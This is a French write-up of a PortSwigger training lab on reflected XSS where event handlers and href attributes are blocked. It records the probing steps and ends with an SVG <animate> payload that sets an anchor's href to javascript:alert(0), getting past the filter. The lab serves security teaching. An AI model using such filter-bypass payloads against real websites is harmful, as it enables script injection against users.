---
icon: code
---

# XSS avec événements et attributs href bloqués

### Reflected XSS with event handlers and href attributes blocked

{% embed url="https://portswigger.net/web-security/cross-site-scripting/contexts/lab-event-handlers-and-href-attributes-blocked" %}

Lab d’XSS réfléchi : certaines balises sont autorisées, mais tous les gestionnaires d’événements et les attributs `href` des ancres sont interdits. L’exploit doit injecter un élément cliquable libellé **"Click"** (ou équivalent) et déclencher `alert()` au clic.

Insérer un élément visible portant le mot **Click** qui, lorsque l’utilisateur clique dessus, exécute `alert()` malgré l’interdiction des gestionnaires d’événements et des `href`.

```javascript
<script>
```

* L’insertion de `<script>` renvoie : _Tag is not allowed_.

<figure><img src="../../.gitbook/assets/image (404).png" alt=""><figcaption></figcaption></figure>

* La balise `<a>` est acceptée (par ex. `<a>test</a>`),

```javascript
<a>test</a>
```

<figure><img src="../../.gitbook/assets/image (405).png" alt="" width="510"><figcaption></figcaption></figure>

L’attribut `href` est refusé — `href="javascript:..."` est bloqué.

```javascript
<a href="javascript:alert(0);"Click me</a>
```

<figure><img src="../../.gitbook/assets/image (406).png" alt=""><figcaption></figcaption></figure>

* Les éléments SVG sont autorisés (`<svg>` est accepté).

```javascript
<svg>
```

<figure><img src="../../.gitbook/assets/image (407).png" alt="" width="563"><figcaption></figcaption></figure>

* Les éléments d’animation SVG (comme `<animate>`) semblent présents et exploitables.

<figure><img src="../../.gitbook/assets/image (408).png" alt=""><figcaption></figcaption></figure>

**Tentatives —**

* Injecter `<script>` → rejeté.
* Utiliser `<a href="javascript:...">` → attribut interdit.
* Contourner le blocage en combinant SVG et éléments d’animation pour transférer une valeur de type `href` vers une ancre et ainsi tenter d’exécuter `javascript:alert(0)` au clic.

```javascript
<svg><a><animate attributeName=href values=javascript:alert(0) /><text x=30 y=30>Click me!</script></a>
```
